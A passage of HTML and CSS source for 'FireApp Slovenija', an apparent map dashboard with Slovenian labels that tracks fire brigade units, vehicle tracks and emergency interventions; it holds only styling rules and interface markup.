.c-item.closed{opacity:.72}
.c-item .c-top{display:flex;align-items:center;justify-content:space-between;gap:8px;flex-wrap:wrap}
.c-item .c-top-l{display:flex;align-items:center;gap:6px;flex-wrap:wrap}
.c-zaz{padding:3px 8px;border-radius:6px;background:rgba(30,41,59,.75);border:1px solid rgba(148,163,184,.18);color:#94a3b8;font:600 11px/1.2 var(--mono)}
.c-live{padding:3px 9px;border-radius:6px;background:#e11d48;color:#fff;font:800 10.5px/1.2 'Inter',system-ui;letter-spacing:.3px}
.c-live.closed{background:#334155;color:#cbd5e1}
.c-cat-r{display:inline-flex;align-items:center;gap:6px;font:700 11.5px/1 'Inter',system-ui;letter-spacing:.4px;color:#e2e8f0}
.c-item .c-desc{font-weight:700;font-size:14.5px;color:#f8fafc;line-height:1.4;letter-spacing:.1px}
.c-item .c-addr{color:#eab308;font-size:12px;font-weight:600;display:flex;align-items:center;gap:5px}
.c-item .c-dept-lbl{font-size:9.5px;font-weight:700;text-transform:uppercase;letter-spacing:.7px;color:#64748b;margin-top:2px}
.c-item .c-depts{display:flex;gap:6px;flex-wrap:wrap}
.c-dchip{padding:3px 9px;border-radius:7px;background:rgba(30,41,59,.85);border:1px solid rgba(148,163,184,.2);color:#cbd5e1;font:600 11px/1.3 'Inter',system-ui}
.src-b{padding:2px 8px;border-radius:6px;font-size:10px;font-weight:800;letter-spacing:.3px;display:inline-block;white-space:nowrap}
.src-fa{background:rgba(255,59,92,.16);color:#ff8da1;border:1px solid rgba(255,59,92,.38)}
.src-ea{background:rgba(56,189,248,.16);color:#7dd3fc;border:1px solid rgba(56,189,248,.38)}

/* Category Legend & Circular Map Pins */
.cat-legend{padding:10px 14px;border-radius:14px;background:#0d121d;border:1px solid rgba(148,163,184,.14);display:flex;gap:14px;flex-wrap:wrap;align-items:center}
.cat-lg{display:inline-flex;align-items:center;gap:6px;font:700 11px/1 'Inter',system-ui;color:#cbd5e1;letter-spacing:.3px}
.cat-sq{width:10px;height:10px;border-radius:3px;display:inline-block}
.cat-pin{position:relative;width:36px;height:36px;display:flex;align-items:center;justify-content:center}
.cat-pin .c-halo{position:absolute;width:36px;height:36px;border-radius:50%;opacity:.35}
.cat-pin.pulse .c-halo{animation:radar 1.8s ease-out infinite}
.cat-pin.pulse .c-core{animation:breathe 1.8s ease-in-out infinite}
@keyframes breathe{0%,100%{transform:scale(1)}50%{transform:scale(1.18)}}
.cat-pin .c-core{position:relative;width:24px;height:24px;border-radius:50%;border:2px solid #fff;box-shadow:0 3px 12px rgba(0,0,0,.55);display:flex;align-items:center;justify-content:center;color:#fff}
.conn{display:inline-flex;align-items:center;gap:6px;padding:4px 10px;border-radius:999px;font-size:11px;font-weight:600;
 background:rgba(34,197,94,.12);color:#4ade80;border:1px solid rgba(34,197,94,.28);white-space:nowrap}
.conn.err{background:rgba(255,59,92,.14);color:#ff7d90;border-color:rgba(255,59,92,.35)}
.conn .c-dot{width:6px;height:6px;border-radius:50%;background:currentColor;animation:pulse 1.8s infinite}

.chips{display:flex;gap:7px;flex-wrap:nowrap;overflow-x:auto;scrollbar-width:none}
.chips::-webkit-scrollbar{display:none}
.chip{display:flex;align-items:center;gap:9px;padding:6px 11px;border:1px solid var(--line);
 border-radius:11px;background:var(--card);min-width:92px;transition:border-color .2s,transform .15s,background .2s}
.chip.clickable{cursor:pointer}
.chip:hover{border-color:var(--line2);background:var(--card-hover)}
.chip.clickable:active{transform:scale(.98)}
.chip .ic{width:28px;height:28px;border-radius:8px;display:flex;align-items:center;justify-content:center;background:rgba(148,163,184,.1);color:var(--muted);flex:none}
.chip.cy .ic{background:rgba(56,189,248,.12);color:var(--cyan)}
.chip.gr .ic{background:rgba(34,197,94,.12);color:var(--green)}
.chip.acc .ic{background:rgba(255,59,92,.12);color:var(--accent)}
.chip .val{display:flex;flex-direction:column}
.chip .n{font-size:15.5px;font-weight:800;line-height:1.1;font-variant-numeric:tabular-nums}
.chip .l{font-size:9.5px;color:var(--muted);text-transform:uppercase;letter-spacing:.5px;margin-top:2px;white-space:nowrap}
.chip.cy .n{color:var(--cyan)}.chip.gr .n{color:var(--green)}.chip.acc .n{color:var(--accent)}
.chip.acc.hot{border-color:rgba(255,59,92,.55);background:rgba(255,59,92,.14);box-shadow:0 0 20px rgba(255,59,92,.22);animation:glow 2s infinite}
@keyframes glow{0%,100%{box-shadow:0 0 14px rgba(255,59,92,.18)}50%{box-shadow:0 0 26px rgba(255,59,92,.42)}}

#prog{flex:1;min-width:100px;max-width:190px}
#prog .bar{height:5px;border-radius:999px;background:rgba(148,163,184,.14);overflow:hidden}
#prog .fill{height:100%;width:0;background:linear-gradient(90deg,var(--cyan),var(--green));transition:width .45s ease;border-radius:999px}
#prog .t{font-size:10px;color:var(--muted);margin-top:4px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}

.top-actions{margin-left:auto;display:flex;align-items:center;gap:6px}
.icon-btn{display:inline-flex;align-items:center;gap:6px;padding:7px 10px;border-radius:10px;border:1px solid var(--line);
 background:var(--card);color:var(--txt);cursor:pointer;font-size:12px;font-weight:600;transition:all .15s;white-space:nowrap}
.icon-btn:hover{background:rgba(56,189,248,.14);border-color:rgba(56,189,248,.45);color:#fff}
.icon-btn.on{background:rgba(34,197,94,.16);border-color:rgba(34,197,94,.45);color:#4ade80}
#clock{font-family:var(--mono);font-variant-numeric:tabular-nums;font-weight:700;font-size:12.5px;color:var(--txt);padding:7px 11px;
 border-radius:10px;background:var(--card);border:1px solid var(--line);white-space:nowrap}

/* Main Workspace (Below Top Bar) */
#wrap{position:absolute;top:64px;left:0;right:0;bottom:0}
#side{position:absolute;top:12px;left:12px;bottom:12px;width:392px;z-index:1100;display:flex;flex-direction:column;
 background:var(--panel);border:1px solid rgba(148,163,184,.18);border-radius:18px;
 box-shadow:0 20px 48px rgba(0,0,0,.6),inset 0 1px 0 rgba(255,255,255,.06);
 backdrop-filter:blur(22px);-webkit-backdrop-filter:blur(22px);transition:transform .25s ease,opacity .2s ease;overflow:hidden}
body.side-collapsed #side{transform:translateX(calc(-100% - 20px));opacity:0;pointer-events:none}

#side .head{padding:12px 12px 10px;border-bottom:1px solid var(--line);display:flex;flex-direction:column;gap:9px}
.tabs{display:grid;grid-template-columns:1fr 1fr 1fr;gap:4px;background:rgba(6,10,17,.65);padding:4px;border-radius:12px;border:1px solid var(--line)}
.tab{display:flex;align-items:center;justify-content:center;gap:5px;padding:7px 6px;border-radius:9px;cursor:pointer;
 color:var(--muted);font-weight:700;font-size:11.5px;transition:all .15s;user-select:none;white-space:nowrap}
.tab.on{background:var(--panel2);color:#fff;box-shadow:0 2px 10px rgba(0,0,0,.35)}
.tab .badge{padding:1px 6px;border-radius:999px;font-size:10px;font-family:var(--mono);background:rgba(148,163,184,.16);color:var(--txt)}
.tab.on .badge{background:rgba(56,189,248,.22);color:var(--cyan)}
.tab#tab_i.on .badge{background:rgba(255,59,92,.25);color:#ff8da1}
.tab#tab_h.on .badge{background:rgba(245,158,11,.22);color:#fbbf24}

.search-wrap{position:relative;display:flex;align-items:center}
.search-ic{position:absolute;left:11px;color:var(--dim);pointer-events:none;display:flex}
input[type=search]{width:100%;padding:8px 30px 8px 32px;border-radius:10px;border:1px solid var(--line);
 background:rgba(6,10,17,.75);color:var(--txt);outline:none;font-size:12.5px;transition:border-color .15s,box-shadow .15s}
input[type=search]:focus{border-color:var(--cyan);box-shadow:0 0 0 3px rgba(56,189,248,.12)}
input[type=search]::placeholder{color:var(--dim)}
#qClear{position:absolute;right:8px;background:none;border:none;color:var(--muted);cursor:pointer;font-size:15px;line-height:1;display:none;padding:2px 4px}
#qClear:hover{color:#fff}

.ctrl-box{background:rgba(6,10,17,.45);border:1px solid var(--line);border-radius:12px;padding:8px 9px;display:flex;flex-direction:column;gap:7px}
.ctrl-lbl{font-size:9.5px;font-weight:700;text-transform:uppercase;letter-spacing:.7px;color:var(--dim);display:flex;align-items:center;justify-content:space-between}

.filter-row{display:flex;gap:6px;flex-wrap:wrap;align-items:center}
.pill{padding:5px 11px;min-height:29px;display:inline-flex;align-items:center;border-radius:999px;border:1px solid rgba(148,163,184,.22);background:rgba(15,23,42,.75);
 color:#cbd5e1;font-size:11.5px;font-weight:600;cursor:pointer;transition:all .15s;user-select:none;white-space:nowrap}
.pill:hover{border-color:var(--line2);color:#fff;background:rgba(30,41,59,.9)}
.pill.on{background:var(--cyan);border-color:var(--cyan);color:#05080f;font-weight:700;box-shadow:0 0 14px rgba(56,189,248,.35)}

.sub-bar{display:flex;align-items:center;justify-content:space-between;gap:8px;font-size:11px;color:var(--muted)}
select#sortSel{background:rgba(6,10,17,.75);color:var(--txt);border:1px solid var(--line);border-radius:8px;padding:4px 8px;font-size:11px;outline:none;cursor:pointer}

.layers-bar{display:flex;gap:6px;flex-wrap:wrap}
.l-pill{display:inline-flex;align-items:center;gap:6px;padding:5px 10px;min-height:28px;border-radius:9px;border:1px solid rgba(148,163,184,.18);
 background:rgba(15,23,42,.45);color:var(--dim);font-size:11px;font-weight:600;cursor:pointer;user-select:none;transition:all .15s;white-space:nowrap}
.l-pill .sw{width:7px;height:7px;border-radius:50%;opacity:.4}
.l-pill.on{color:#f8fafc;background:rgba(30,41,59,.95);border-color:rgba(148,163,184,.45);box-shadow:inset 0 1px 0 rgba(255,255,255,.06)}
.l-pill.on .sw{opacity:1}

.sec-pin{display:flex;align-items:center;justify-content:space-between;padding:4px 6px 6px;font-size:10.5px;font-weight:800;text-transform:uppercase;letter-spacing:.6px;color:#ff8da1}
.sec-pin button{background:none;border:none;color:var(--cyan);font-size:11px;font-weight:700;cursor:pointer;padding:0}
.sec-pin button:hover{text-decoration:underline}
.row.iv-card{background:rgba(45,10,20,.38);border-color:rgba(255,59,92,.28)}
.row.iv-card:hover{background:rgba(65,14,28,.55);border-color:rgba(255,59,92,.55)}

.sheet-handle{display:none;width:42px;height:4px;border-radius:999px;background:rgba(148,163,184,.4);margin:8px auto 2px;cursor:pointer;flex:none}
#mobOpenBtn{display:none;position:absolute;bottom:16px;left:50%;transform:translateX(-50%);z-index:1060;
 padding:10px 18px;border-radius:999px;border:1px solid rgba(56,189,248,.5);background:rgba(10,15,26,.92);
 color:#fff;font-size:13px;font-weight:700;box-shadow:0 10px 28px rgba(0,0,0,.6);backdrop-filter:blur(16px);cursor:pointer;white-space:nowrap}

#list{overflow:auto;padding:8px;flex:1}
.row{display:flex;gap:10px;align-items:flex-start;padding:10px 11px;border-radius:11px;cursor:pointer;
 border:1px solid transparent;margin-bottom:5px;background:rgba(15,23,42,.4);transition:all .15s}
.row:hover{background:rgba(30,41,59,.78);border-color:var(--line2);transform:translateY(-1px)}
.row.sel{background:rgba(56,189,248,.12);border-color:rgba(56,189,248,.45)}
.row .bar{width:4px;align-self:stretch;border-radius:4px;background:var(--slate);flex:none}
.row .main{min-width:0;flex:1}
.row .nm{font-weight:700;font-size:13px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis;color:#f8fafc}
.row .meta{color:var(--muted);font-size:11px;margin-top:3px;display:flex;gap:6px;flex-wrap:wrap;align-items:center}
.row .veh-prev{margin-top:5px;display:flex;gap:4px;flex-wrap:wrap}
.vchip{font-size:10px;padding:1px 6px;border-radius:6px;background:rgba(34,197,94,.12);border:1px solid rgba(34,197,94,.24);color:#cbd5e1;white-space:nowrap}
.tag{padding:1px 7px;border-radius:999px;font-size:10px;font-weight:700;letter-spacing:.2px;font-family:var(--mono)}
.tag.g{background:rgba(34,197,94,.16);color:#4ade80;border:1px solid rgba(34,197,94,.3)}
.tag.o{background:rgba(245,158,11,.16);color:#fbbf24;border:1px solid rgba(245,158,11,.3)}
.tag.r{background:rgba(100,116,139,.18);color:#cbd5e1}
.tag.s{background:rgba(51,65,85,.35);color:#94a3b8}
.tag.real{background:rgba(255,59,92,.2);color:#ff8da1;border:1px solid rgba(255,59,92,.4)}
#empty{padding:28px 16px;color:var(--muted);text-align:center;font-size:12.5px}

/* Right Detail Inspector Drawer */
#detail{position:absolute;top:64px;right:12px;bottom:56px;width:348px;z-index:1080;display:flex;flex-direction:column;
 background:var(--panel);border:1px solid rgba(148,163,184,.18);border-radius:18px;
 box-shadow:0 20px 48px rgba(0,0,0,.6),inset 0 1px 0 rgba(255,255,255,.06);
 backdrop-filter:blur(22px);-webkit-backdrop-filter:blur(22px);
 transform:translateX(calc(100% + 24px));opacity:0;pointer-events:none;transition:transform .24s ease,opacity .2s ease;overflow:hidden}
#detail.open{transform:translateX(0);opacity:1;pointer-events:auto}
#detail .d-head{padding:12px 14px;border-bottom:1px solid var(--line);display:flex;align-items:flex-start;justify-content:space-between;gap:10px}
#detail .d-title{font-weight:800;font-size:14px;color:#fff;line-height:1.3}
#detail .d-sub{font-size:11px;color:var(--muted);margin-top:2px}
#dClose{background:rgba(148,163,184,.12);border:1px solid var(--line);color:var(--muted);border-radius:8px;width:28px;height:28px;cursor:pointer;font-size:16px;line-height:1;flex:none}
#dClose:hover{color:#fff;background:rgba(255,59,92,.2);border-color:rgba(255,59,92,.4)}
#detail .d-body{padding:12px 14px;overflow:auto;flex:1;display:flex;flex-direction:column;gap:10px}
.d-sec{font-size:10.5px;font-weight:700;text-transform:uppercase;letter-spacing:.6px;color:var(--muted);margin-top:4px}
.d-card{padding:9px 10px;border-radius:10px;background:rgba(15,23,42,.55);border:1px solid var(--line);display:flex;flex-direction:column;gap:4px}
.d-card .dc-top{display:flex;align-items:center;justify-content:space-between;gap:8px;font-weight:700;font-size:12.5px}
.d-card .dc-meta{font-size:11px;color:var(--muted);display:flex;gap:8px;flex-wrap:wrap;align-items:center}
.d-actions{display:flex;gap:6px;margin-top:4px}
.d-btn{flex:1;padding:6px 8px;border-radius:8px;border:1px solid rgba(56,189,248,.4);background:rgba(56,189,248,.14);color:#e0f2fe;font-size:11px;font-weight:600;cursor:pointer;text-align:center}
.d-btn:hover{background:rgba(56,189,248,.25)}
.d-btn.sec{border-color:var(--line);background:rgba(148,163,184,.1);color:var(--txt)}
.d-btn.sec:hover{background:rgba(148,163,184,.2)}

/* Toast Alert */
#toast{position:absolute;top:78px;left:50%;transform:translateX(-50%) translateY(-20px);z-index:1300;
 display:flex;align-items:center;gap:12px;padding:10px 14px;border-radius:12px;
 background:rgba(255,45,85,.18);border:1px solid rgba(255,59,92,.55);color:#fff;
 backdrop-filter:blur(16px);box-shadow:0 12px 32px rgba(255,45,85,.28);
 opacity:0;pointer-events:none;transition:all .25s ease;max-width:460px}
#toast.show{opacity:1;pointer-events:auto;transform:translateX(-50%) translateY(0)}
#toast .t-dot{width:9px;height:9px;border-radius:50%;background:#ff3b5c;box-shadow:0 0 10px #ff3b5c;flex:none}
#toast .t-txt{font-size:12px;line-height:1.35;min-width:0}
#toast .t-txt b{display:block;font-size:12.5px}
#toast button{background:rgba(255,255,255,.16);border:none;color:#fff;border-radius:7px;padding:5px 10px;font-size:11px;font-weight:700;cursor:pointer;white-space:nowrap}
#toast button:hover{background:rgba(255,255,255,.28)}

/* Map Controls & Overlays */
#basemapBar{position:absolute;top:12px;right:12px;z-index:1050;display:flex;gap:4px;padding:4px;border-radius:12px;
 background:var(--panel);border:1px solid rgba(148,163,184,.18);box-shadow:var(--shadow);backdrop-filter:blur(16px)}
.bm-btn{padding:6px 11px;border-radius:8px;border:none;background:transparent;color:var(--muted);font-size:11.5px;font-weight:600;cursor:pointer;transition:all .15s}
.bm-btn:hover{color:#fff;background:rgba(148,163,184,.12)}
.bm-btn.on{background:var(--cyan);color:#06121e;font-weight:700}

#followBanner{position:absolute;top:60px;left:50%;transform:translateX(-50%);z-index:1050;display:none;align-items:center;gap:10px;
 padding:7px 12px;border-radius:10px;background:rgba(14,165,233,.2);border:1px solid rgba(56,189,248,.5);
 color:#e0f2fe;font-size:12px;font-weight:600;backdrop-filter:blur(12px);box-shadow:var(--shadow)}
#followBanner button{background:rgba(255,255,255,.14);border:none;color:#fff;border-radius:6px;padding:3px 8px;cursor:pointer;font-size:11px;font-weight:700}
#followBanner button:hover{background:rgba(255,255,255,.25)}

#legend{position:absolute;right:12px;bottom:12px;z-index:1000;background:var(--panel);border:1px solid var(--line);
 border-radius:12px;padding:7px 13px;font-size:11px;color:var(--muted);backdrop-filter:blur(14px);
 display:flex;gap:11px;flex-wrap:wrap;align-items:center;box-shadow:var(--shadow)}
#legend b{color:var(--txt);font-weight:700}
.lg{display:flex;gap:5px;align-items:center}
.lg-sep{width:1px;height:14px;background:var(--line)}
.lg-note{color:#94a3b8;font-size:10.5px;font-weight:600}
#coords{font-family:var(--mono);font-size:10.5px;color:#cbd5e1}
.sw{width:9px;height:9px;border-radius:50%;display:inline-block}

/* Tactical Vehicle & Pulsing Intervention Markers + Side Labels */
.veh-wrap,.iv-wrap{position:relative;display:flex;align-items:center}
.veh-pin{position:relative;width:18px;height:18px;border-radius:50%;display:flex;align-items:center;justify-content:center;
 background:#0b1220;border:2px solid #22c55e;box-shadow:0 0 10px rgba(34,197,94,.55);transition:transform .15s}
.veh-pin.g{border-color:#22c55e;box-shadow:0 0 12px rgba(34,197,94,.65)}
.veh-pin.o{border-color:#f59e0b;box-shadow:0 0 10px rgba(245,158,11,.5)}
.veh-pin .v-dot{width:6px;height:6px;border-radius:50%;background:#22c55e}
.veh-pin.o .v-dot{background:#f59e0b}
.veh-lbl{position:absolute;left:21px;top:50%;transform:translateY(-50%);white-space:nowrap;
 padding:1px 6px;border-radius:6px;background:rgba(8,13,24,.86);border:1px solid rgba(148,163,184,.25);
 color:#e2e8f0;font:600 10px/1.3 var(--mono);box-shadow:0 3px 10px rgba(0,0,0,.4);pointer-events:none}
.veh-lbl .sp{color:#4ade80}
.veh-lbl.o .sp{color:#fbbf24}

.iv-pin{position:relative;width:38px;height:38px;display:flex;align-items:center;justify-content:center}
.iv-pin .ring{position:absolute;width:38px;height:38px;border-radius:50%;background:rgba(255,59,92,.42);animation:radar 1.7s ease-out infinite}
.iv-pin .core{position:relative;width:20px;height:20px;border-radius:50%;background:#ff2d55;border:2.5px solid #fff;
 box-shadow:0 0 16px rgba(255,45,85,.95);display:flex;align-items:center;justify-content:center;color:#fff}
.iv-lbl{position:absolute;left:42px;top:50%;transform:translateY(-50%);white-space:nowrap;max-width:180px;overflow:hidden;text-overflow:ellipsis;
 padding:3px 8px;border-radius:8px;background:rgba(45,10,20,.92);border:1px solid rgba(255,59,92,.55);
 color:#ffe4e6;font:700 11px/1.3 'Inter',system-ui;box-shadow:0 4px 14px rgba(255,45,85,.35);pointer-events:none}
.iv-pin.old .ring{display:none}
.iv-pin.old .core{background:#7f1d1d;border-color:#fca5a5;box-shadow:0 0 8px rgba(127,29,29,.7)}
.iv-lbl.old{background:rgba(30,10,14,.88);border-color:rgba(153,27,27,.55);color:#fca5a5;box-shadow:0 3px 10px rgba(0,0,0,.4)}
@keyframes radar{0%{transform:scale(.6);opacity:.95}100%{transform:scale(2.2);opacity:0}}

.tt-card{font:12px/1.4 'Inter',system-ui;color:#f8fafc;min-width:170px;max-width:260px;white-space:normal}
.tt-card .tt-h{font-weight:800;font-size:12.5px;color:#fff;margin-bottom:2px}
.tt-card .tt-sub{color:#94a3b8;font-size:11px}
.tt-card .tt-row{display:flex;gap:6px;align-items:center;flex-wrap:wrap;margin-top:5px}

/* Dark Leaflet Overrides */
.leaflet-control-zoom{border:1px solid var(--line)!important;border-radius:11px!important;overflow:hidden;box-shadow:var(--shadow)!important}
.leaflet-control-zoom a{background:var(--panel2)!important;color:var(--txt)!important;border-bottom:1px solid var(--line)!important}
.leaflet-control-zoom a:hover{background:#1e293b!important;color:#fff!important}
.leaflet-popup-content-wrapper,.leaflet-popup-tip{background:rgba(10,15,26,.96)!important;color:var(--txt)!important;
 border:1px solid var(--line2);box-shadow:var(--shadow)!important;border-radius:12px!important}
.leaflet-popup-close-button{color:var(--muted)!important}
.leaflet-tooltip{background:rgba(10,15,26,.95)!important;color:var(--txt)!important;border:1px solid var(--line2)!important;border-radius:8px!important;font-size:11px!important;padding:4px 8px!important}
.pop{font:12px/1.45 'Inter',system-ui;color:var(--txt);min-width:175px}
.pop .pt{font-size:13px;font-weight:700;color:#fff;margin-bottom:2px}
.pop .pm{color:var(--muted);font-size:11px;margin-top:2px}
.pop .pgrid{display:flex;gap:8px;align-items:center;flex-wrap:wrap;margin-top:6px;padding-top:6px;border-top:1px solid var(--line)}
.pop .pbtn{margin-top:7px;width:100%;padding:5px 8px;border-radius:7px;border:1px solid rgba(56,189,248,.4);background:rgba(56,189,248,.14);color:#e0f2fe;font-size:11px;font-weight:600;cursor:pointer}
.pop .pbtn:hover{background:rgba(56,189,248,.25)}

.scroll::-webkit-scrollbar{width:7px}.scroll::-webkit-scrollbar-thumb{background:rgba(148,163,184,.25);border-radius:999px}
.scroll::-webkit-scrollbar-thumb:hover{background:rgba(148,163,184,.4)}

@media(max-width:1024px){
  #prog{display:none}
  #side{width:320px}
  #detail{width:300px}
}
@media(max-width:640px){
  #top{height:54px;padding:0 8px;gap:6px}
  #wrap{top:54px}
  #brand{font-size:13.5px;gap:6px}
  #brand .sub,#connPill,#clock{display:none}
  .chips{gap:5px}
  .chip{min-width:60px;padding:4px 8px;border-radius:9px}
  .chip .n{font-size:13.5px}
  .chip .l{font-size:8.5px}
  .chip.cy,.chip#chip_trk,.chip:nth-child(3){display:none}
  .chip .ic,.hide-sm{display:none}
  #btnFit{padding:6px 8px;font-size:11px}
  #btnSide{padding:6px 9px;font-size:11px}
  #basemapBar{top:10px;right:8px}
  .bm-btn{padding:6px 9px;font-size:11px}
  #side{left:8px;right:8px;bottom:8px;top:auto;width:auto;height:56%;border-radius:20px}
  body.side-collapsed #side{transform:translateY(calc(100% + 24px))}
  body.side-collapsed #mobOpenBtn{display:inline-flex;align-items:center;gap:8px}
  .sheet-handle{display:block}
  .filter-row,.layers-bar{flex-wrap:nowrap;overflow-x:auto;scrollbar-width:none;-webkit-overflow-scrolling:touch}
  .filter-row::-webkit-scrollbar,.layers-bar::-webkit-scrollbar{display:none}
  #detail{left:8px;right:8px;bottom:8px;top:auto;width:auto;height:auto;max-height:52%;border-radius:20px;z-index:1150;transform:translateY(calc(100% + 24px))}
  #detail.open{transform:translateY(0)}
  #eaView{top:0;left:0;right:0;bottom:0;border-radius:0}
  #comboView{top:0;padding:8px 8px 24px}
  .combo-inner{gap:10px}
  #comboMapWrap{height:46vh;min-height:280px;border-radius:16px}
  #comboOverlay{top:8px;right:8px;padding:4px 8px;font-size:11px}
  .cat-legend{padding:8px 10px;gap:8px 10px;border-radius:12px}
  .cat-lg{font-size:10px}
  #comboPanel{margin-top:2px;border-radius:16px}
  .c-head{padding:10px 12px;gap:8px}
  .c-title-group{width:100%;justify-content:space-between;margin-right:0}
  .c-filters{width:100%;overflow-x:auto;padding-bottom:2px;scrollbar-width:none;-webkit-overflow-scrolling:touch}
  .c-filters::-webkit-scrollbar{display:none}
  #cq{width:100%!important;margin-left:0!important;font-size:12px;padding:8px 12px}
  .c-list{padding:10px 12px;gap:8px}
  .c-item{padding:12px 12px;gap:6px;border-radius:12px}
  .c-item .c-desc{font-size:13.5px}
  .c-zaz{font-size:10px;padding:2px 6px}
  .c-live{font-size:9.5px;padding:2px 7px}
  .sw-btn{padding:5px 8px;font-size:11px}
  #legend{display:none}
}
</style></head><body>
<div id="top">
  <div id="brand">
    <div class="brand-emblem"><svg width="16" height="16" viewBox="0 0 24 24" fill="currentColor"><path d="M12 2c.5 3.5 3 5.5 3 9a3 3 0 1 1-6 0c0-1.6.7-3 1.5-4.2C8.2 8.2 7 10.6 7 13a5 5 0 0 0 10 0c0-4.2-2.5-7.4-5-11z"/></svg></div>
    FireApp <span class="sub">SLOVENIJA</span>
  </div>
  <div class="app-sw">
    <button class="sw-btn on" id="navCombo">ZDRUŽENO</button>
    <button class="sw-btn" id="navFire">FireApp</button>
    <button class="sw-btn" id="navEa">EAResponder</button>
  </div>
  <span class="conn" id="connPill"><span class="c-dot"></span><span id="connTxt">Povezano</span></span>
  <div class="chips">
    <div class="chip cy">
      <div class="ic"><svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M3 21h18M5 21V7l7-4 7 4v14M9 21v-6h6v6"/></svg></div>
      <div class="val"><span class="n" id="s_depts">–</span><span class="l">Društva</span></div>
    </div>
    <div class="chip gr clickable" id="chip_units" title="Prikaži aktivne enote">
      <div class="ic"><svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M10 17h4V5H2v12h3m15 0h2v-3.34a4 4 0 0 0-1.17-2.83L19 9h-5v8h1"/><circle cx="7.5" cy="17.5" r="2.5"/><circle cx="17.5" cy="17.5" r="2.5"/></svg></div>
      <div class="val"><span class="n" id="s_units">–</span><span class="l">Enote ≤ 1h</span></div>
    </div>
    <div class="chip">
      <div class="ic"><svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M22 12h-4l-3 9L9 3l-3 9H2"/></svg></div>
      <div class="val"><span class="n" id="s_active">–</span><span class="l">Aktivna</span></div>
    </div>
    <div class="chip acc clickable" id="chip_iv" title="Prikaži intervencije">
      <div class="ic"><svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M10.29 3.86L1.82 18a2 2 0 0 0 1.71 3h16.94a2 2 0 0 0 1.71-3L13.71 3.86a2 2 0 0 0-3.42 0z"/><line x1="12" y1="9" x2="12" y2="13"/><line x1="12" y1="17" x2="12.01" y2="17"/></svg></div>
      <div class="val"><span class="n" id="s_iv">–</span><span class="l">Intervencije</span></div>
    </div>
    <div class="chip clickable" id="chip_trk" title="Prikaži sledi">
      <div class="ic"><svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><polyline points="22 12 18 12 15 21 9 3 6 12 2 12"/></svg></div>
      <div class="val"><span class="n" id="s_trk">–</span><span class="l">Sledi</span></div>
    </div>
  </div>
  <div id="prog"><div class="bar"><div class="fill" id="pfill"></div></div><div class="t" id="ptxt">začenjam pregled…</div></div>
  <div class="top-actions">
    <button class="icon-btn hide-sm" id="btnActive" title="Povečaj na aktivna vozila (≤ 1h)">◎ Aktivne</button>
    <button class="icon-btn" id="btnFit" title="Centriraj na Slovenijo">⌖ Slovenija</button>
    <button class="icon-btn hide-sm" id="btnSound" title="Zvočno opozorilo ob novi intervenciji">🔔 Zvok</button>
    <button class="icon-btn hide-sm" id="btnFs" title="Celozaslonski način">⛶</button>
    <button class="icon-btn" id="btnSide" title="Skrij/prikaži stransko vrstico">☰ Plošča</button>
    <div id="clock">--:--:--</div>
  </div>
</div>

<div id="wrap">
  <div id="side">
    <div class="sheet-handle" id="sheetHandle" title="Zapri seznam"></div>
    <div class="head">
      <div class="tabs">
        <div class="tab on" id="tab_u">Enote <span class="badge" id="b_u">0</span></div>
        <div class="tab" id="tab_i">Intervencije <span class="badge" id="b_i">0</span></div>
        <div class="tab" id="tab_h">Zgodovina <span class="badge" id="b_h">0</span></div>
      </div>
      <div class="search-wrap">
        <span class="search-ic"><svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><circle cx="11" cy="11" r="8"/><line x1="21" y1="21" x2="16.65" y2="16.65"/></svg></span>
        <input type="search" id="q" placeholder="Išči društvo, vozilo ali intervencijo… ( / )">
        <button id="qClear" title="Počisti iskanje">×</button>
      </div>
      <div class="ctrl-box">
        <div class="ctrl-lbl"><span>Filtri</span></div>
        <div class="filter-row" id="uFilters">
          <span class="pill on" data-uf="all">Vsa</span>
          <span class="pill" data-uf="active">Aktivna</span>
          <span class="pill" data-uf="10m">≤ 10 min</span>
          <span class="pill" data-uf="1h">≤ 1 ura</span>
          <span class="pill" data-uf="history">Zgodovina</span>
        </div>
        <div class="filter-row" id="iFilters" style="display:none">
          <span class="pill on" data-if="all">Vse</span>
          <span class="pill" data-if="geo">Z lokacijo</span>
          <span style="margin-left:auto;font-size:10.5px;color:var(--muted);display:flex;align-items:center;gap:5px">
            <span>Na mapi:</span>
            <select id="ivAgeSel" style="background:rgba(6,10,17,.85);color:var(--txt);border:1px solid var(--line2);border-radius:7px;padding:3px 6px;font-size:10.5px;outline:none;cursor:pointer">
              <option value="3600">≤ 1 ura</option>
              <option value="7200" selected>≤ 2 uri</option>
              <option value="10800">≤ 3 ure</option>
              <option value="21600">≤ 6 ur</option>
              <option value="43200">≤ 12 ur</option>
              <option value="86400">≤ 24 ur</option>
              <option value="0">Vse</option>
            </select>
          </span>
        </div>
      </div>
      <div class="ctrl-box">
        <div class="ctrl-lbl"><span>Sloji na zemljevidu</span></div>
        <div class="layers-bar">
          <span class="l-pill" data-layer="units"><span class="sw" style="background:var(--green)"></span>Enote</span>
          <span class="l-pill on" data-layer="tracks"><span class="sw" style="background:var(--cyan)"></span>Sledi</span>
          <span class="l-pill on" data-layer="iv"><span class="sw" style="background:var(--accent)"></span>Intervencije</span>
          <span class="l-pill" data-layer="stations"><span class="sw" style="background:#60a5fa"></span>Domovi</span>
          <span class="l-pill on" data-layer="labels"><span class="sw" style="background:#e2e8f0"></span>Oznake</span>
        </div>
      </div>
      <div class="sub-bar">
        <span id="cnt">0 zadetkov</span>
        <select id="sortSel" title="Razvrsti">
          <option value="recent">Najnovejše</option>
          <option value="name">Ime A–Ž</option>
          <option value="units">Št. enot</option>
        </select>
      </div>
    </div>
    <div id="list" class="scroll"></div>
  </div>

  <div id="map"></div>
  <div id="comboView">
    <div class="combo-inner">
      <div id="comboMapWrap">
      <div id="comboMap"></div>
        <div id="comboOverlay">
          <span id="cLiveBadge" style="color:#ff8da1">● 0 aktivnih</span>
